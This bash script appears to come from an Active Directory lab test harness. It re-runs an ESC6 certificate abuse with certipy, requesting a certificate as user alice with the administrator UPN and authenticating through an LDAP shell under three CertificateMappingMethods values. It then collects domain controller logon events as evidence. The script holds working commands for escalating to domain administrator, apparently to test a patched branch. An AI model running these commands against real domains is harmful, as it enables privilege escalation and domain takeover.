#!/usr/bin/env bash
# Item 68 / 15 redo: ESC6b over Schannel with the verified CMM readback for
# each cell (0x18, 0x4, 0x1F). Uses the plain ESC6 certificate from item 68.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/68"; mkdir -p "$OUT"; cd "$LAB"
guard_branch patched-3932
: > "$OUT/esc6b-run.log"
if ! kali "test -s plain.pfx" >/dev/null 2>&1; then
    log "plain.pfx missing, re-issuing ESC6 -upn cert"
    kali "timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -upn administrator@lab.local -out plain > plain-req.txt 2>&1"
fi
for cmm in 0x18 0x4 0x1F; do
    tag="esc6b-$cmm"
    log "CMM $cmm with verified readback"
    set_dc 2 "$cmm" "$tag" | tail -6 | tee -a "$OUT/esc6b-run.log"
    val=$(grep -aE 'after_cmm_hex=' "$OUT/state-dc-$tag.txt" 2>/dev/null | tail -1)
    log "  readback: $val"
    kali "printf 'whoami\\nexit\\n' | timeout 120 certipy auth -pfx plain.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-$tag.txt 2>&1; echo RC=\$? >> ldap-$tag.txt"
    log "  result: $(kali "grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=' ldap-$tag.txt | head -2 | tr '\n' ' '")"
done
set_dc 2 0x18 esc6b-restore >/dev/null 2>&1
push "$DC01_NAME" r3/ps/r3-25-dc-security-events.ps1
gc "$DC01_NAME" 240000 -Command "& 'C:\lab\r3-25-dc-security-events.ps1' -Minutes 90 -Tag 68b" | tail -2
pull "$DC01_NAME" 'C:\lab\export\r3-sec-68b.xml' "$OUT/sec-68b.xml"
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "ESC6b verified CMM cells, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  for cmm in 0x18 0x4 0x1F; do
    echo "--- CMM $cmm ---"; grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-esc6b-$cmm.txt" 2>/dev/null
    grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=' "$OUT/kali/ldap-esc6b-$cmm.txt" 2>/dev/null | head -4
  done
  echo "--- 4624 certificate fields ---"; grep -aoE '<Data Name="(TargetUserName|AuthenticationPackageName|CertificateSubject|CertificateThumbprint|CertificateSerialNumber|CertificateIssuerName)">[^<]*' "$OUT/sec-68b.xml" 2>/dev/null | tail -30
} > "$OUT/esc6b-summary.txt"
cat "$OUT/esc6b-summary.txt"
echo "RESULT: ESC6B_REDO_DONE"
